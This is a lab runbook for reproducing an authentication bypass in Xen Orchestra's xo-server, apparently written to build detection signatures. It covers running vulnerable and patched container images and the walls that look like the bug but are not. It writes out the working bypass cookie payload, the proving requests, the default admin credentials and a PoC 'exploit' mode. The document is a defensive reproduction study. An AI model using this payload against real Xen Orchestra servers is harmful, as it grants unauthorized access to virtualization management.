# Xen Orchestra (xo-server) — lab runbook

Per-application notes for CVE-2026-133469 (Vates SA-2026-062 / GHSA-2r3w-c2vx-fv5g). The generic
pipeline is in `skills/exploit-signature-pipeline.md`; this file carries only what the generic
skill cannot: which image actually runs, what the image does not ship, and the walls that look like
the bug and are not.

## Running a victim on ff-apache02 (10.20.0.226)

The lab has no docker-on-the-node; it has podman behind the fleet key, and the community image
namespace is the only place to get a pinned xo-server without building the monorepo:

    ssh -i ~/.ssh/fleet_dispatch_key operator@10.20.0.226 'sudo -n podman pull docker.io/ronivay/xen-orchestra:5.211.1'
    ssh -i ~/.ssh/fleet_dispatch_key operator@10.20.0.226 \
      'sudo -n podman run -d --name ff-xo-133469 -p 8108:80 -e HTTP_PORT=80 docker.io/ronivay/xen-orchestra:5.211.1'

Measured commands and timings (2026-11-29): the pull is ~2.3 GB and takes 2-3 minutes; the
container's entrypoint renders `/etc/xo-server/config.toml` from `/xo-server.toml.j2` using
`HTTP_PORT`, starts redis, then starts xo-server under monit — **allow 15-20 s before the first
request or the listener answers connection-refused and the PoC records a wall that is not a
vulnerability**. `HTTP_PORT=80` with no `HTTPS_PORT` gives a plaintext listener, which is what the
`behind-lb-plain` gateway front needs (the drupal pair's topology choice, reused).

Tag facts, measured rather than assumed:

| image | package version | behaviour on `authenticationToken=j:%7B%7D` |
|---|---|---|
| `ronivay/xen-orchestra:5.211.1` | `5.211.1` | `307` → authenticated (pre-fix `_getAuthenticationToken`) |
| `ronivay/xen-orchestra:5.213.0` | `5.213.0` | `401 invalid credentials` (tree carries PR #10748's guard) |
| `ronivay/xen-orchestra:5.214.1`, `:latest` | newer | not used for this entry |

## Walls that are not the bug

1. **The version the CVE names is not the version that reproduces.** The CVE and Vates name
   xo-server 5.213.0 as affected (fixed in 5.213.1) — but the *image* tagged 5.213.0 already
   contains the fix:

       const isNonEmptyString = value => typeof value === 'string' && value.length !== 0
       ...
       if (!isNonEmptyString(tokenId)) { return }          // packages/xo-server/src/xo-mixins/authentication.mjs

   The build postdates the patch. Reading the shipped source before sending requests is what stops
   this from being read as "the CVE is wrong": use the image whose tree still has
   `first(properties ?? id)` (5.211.1) as the victim, and keep 5.213.0 beside it as the fixed twin.
   `lab/xo-133469/provision.sh` records the pair and the reason.

2. **npm cannot be used to pick a victim here.** `curl https://registry.npmjs.org/xo-server`
   reports `dist-tags.latest = 5.7.4` (measured), and the npm advisory line reads
   `<= 5.7.4, patched: none` — npm publishing stopped at 5.7.4 while the product moved on. Match
   the vendor's product versions (Xen Orchestra 6.x ↔ xo-server 5.2xx), not the npm registry.

3. **A Xen Orchestra with no tokens proves nothing.** `{}` is an *unfiltered* token lookup: with
   an empty token collection the lookup finds nothing and the answer is 401 for the bypass too. The
   image ships the default `admin@admin.net` / `admin` account but **no authentication token**, so
   the runbook's provisioning step is the same shape as `wp core install` in
   `lab/apps/wordpress.md`: mint a token first.

       curl -s -u admin@admin.net:admin -H 'Content-Type: application/json' -d '{}' -XPOST \
         http://127.0.0.1:8108/rest/v0/users/<uuid>/authentication_tokens      # -> 201 {"token":{...}}

4. **The redirect target moves between the twins, so take it from the answer, not from a guess.**
   The vulnerable twin's 307 for `/rest/v0/users/me` carries
   `Location: /rest/v0/users/35cf07ff-f521-4a25-ac06-a0f74182fa14` (recorded in
   `data/lab/poc-runs/CVE-2026-133469-20261129T0445Z/with-control/bodies/03.headers`, and the body
   repeats it as `Temporary Redirect. Redirecting to /rest/v0/users/<uuid>`); the 307 for the
   *listing* route is a different body (108 bytes, sha256 `c5e28a0c57016bed`) and the fixed twin
   answers 401 to `/rest/v0/users/me` altogether, so there is no Location to read there.
   (Corrected after the PR #42 review: this wall used to say the header was *absent* on both twins,
   which the recorded response headers contradict - an early ad-hoc probe on a route that no longer
   reproduced it had been written down as a property of the build. `lab/xo-133469/poc.py` mints its
   token through `/rest/v0/users/<uuid>/authentication_tokens`, which is why it never needs to parse
   a Location to know the uuid; the docstring's claim that `check` prints the header is the same
   kind of overstatement - `check` prints the status line, the body and the sha.)

5. **An authenticated answer and a *vulnerable* answer are different claims.** The separated pair
   is `token_raw_issued` versus `no-cookie` on each twin: on 5.211.1 the raw token the application
   issued answers `307` with sha256 `c5e28a0c57016bed` (108 bytes) and so do *both* empty-token
   spellings, byte for byte, while `no-cookie` and a bogus token answer `401` (`ae556ea2…`, 36
   bytes); on 5.213.0 the raw token still answers 307 (`eece51b045d3cbd6`) and both empty spellings
   answer 401 (`ae556ea2…`). Quoting the hash pairs is how the runbook wants the effect recorded
   rather than a bare status code.

       Do not carry over the older claim that `j:{"token":"…"}` on the *fixed* twin answers 307:
       the repo's evidence covers the raw-token form there (`check-patched.txt`) and the JSON form
       only as the bogus-token negative on the vulnerable twin (`token_json_bogus -> 401`). The
       ad-hoc probe that measured it (`/tmp/xo-token2.sh`, kept off the repo) is not reproducible
       from the tree, so the claim is dropped until it is re-measured by `poc.py`.

6. **A bogus non-empty token must stay rejected.** `j:{"token":"deadbeef…"}` answers `401` on the
   vulnerable victim too (measured) — if it answered 200, the victim would be accepting any cookie
   and the bypass would be an artefact of a loose front end. The store's `header_negative` fixtures
   carry it for exactly that reason.

## The request that proves it, and its negative controls

    # vulnerable victim :8108 (5.211.1)                     # fixed twin :8109 (5.213.0)
    GET /rest/v0/users/me/authentication_tokens             # 401 (baseline: route needs a credential)
    Cookie: authenticationToken=j:%7B%7D                    # 307 -> /rest/v0/users/35cf07ff-...  | 401
    Cookie: authenticationToken=j:{}                        # 307 -> same user, same body hash    | 401
    Cookie: authenticationToken=j:%7B%22token%22%3A%22deadbeef…%22%7D   # 401 on both twins
    Cookie: authenticationToken=<minted token>              # 307 on both (the control path works) | 307
    GET /                                                    # 302 -> /signin on both (benign control)

Reproduce with `python3 lab/xo-133469/poc.py check --target http://10.20.0.226:8108` (or the
`exploit` mode, which prints `EXPLOITED` / `NOT-VULNERABLE` and refuses to average mismatched
answers), and with `data/lab/poc-runs/CVE-2026-133469-20261129T0445Z/run-lab.sh` for the pair plus
the gateway A/B.

## Every other measured quirk worth keeping

* The container's HTTP responses on the REST API carry `{"error": "invalid credentials"}` (36 bytes)
  for every refused credential shape — the body is identical, so a matrix that hashes bodies can
  tell "no cookie" from "wrong cookie" but not from "empty JSON cookie on a fixed tree"; that is
  why the *pair* of victims, not the body, carries the argument.
* `POST /rest/v0/users/me/authentication_tokens` with Basic auth on 5.211.1 answers `307` (empty
  body) while 5.213.0 answers `201` with the token — use the canonical user path (wall 4) and the
  answer is the same on both.
* The vulnerable image's token record is what the bypass discloses (`last_uses` shows the IPs that
  used it), which is a useful audit signal for a real incident: an unexpected `last_uses` entry on
  a token whose owner you did not expect is the trace this attack leaves behind.

## The wall that was not the CVE: a red `gate` on a PR that changed nothing to do with it

PR #42 sat unmerged for a session because `gate` was red while `bin/check.sh --all` was green in the
worktree, and the session before this one could not read the CI log (a stale cached token, 401) and
concluded "specific to the CI environment or the exported tree". It was neither: one test,
`tests/unit/test_claim_expiry.py`, asserted a result that depends on the wall clock (see
`lab/exploits/CVE-2026-133469/attempt-notes.md`, session 2). Two rules came out of it, both general:

* **Read the job log before ruling anything out.** `bin/github-token.py` mints a fresh installation
  token; `curl -H "Authorization: token $TOK" -L
  https://api.github.com/repos/17-of-12/fleet-filter/actions/jobs/<job_id>/logs` follows the redirect
  to the log. A check run's own `output.logs_url` is often null, and the cached token file goes stale
  after an hour - which is what made the previous session give up on it.
* **Compare the two interpreter rows in that log.** `check.sh` runs every test under each interpreter
  in `PYTHONS`; when one says FAIL and the other PASS on the same file, the assertion is measuring the
  interpreter (time, ordering, environment) and not the code. That is a flake to fix, not an
  environment to reproduce.
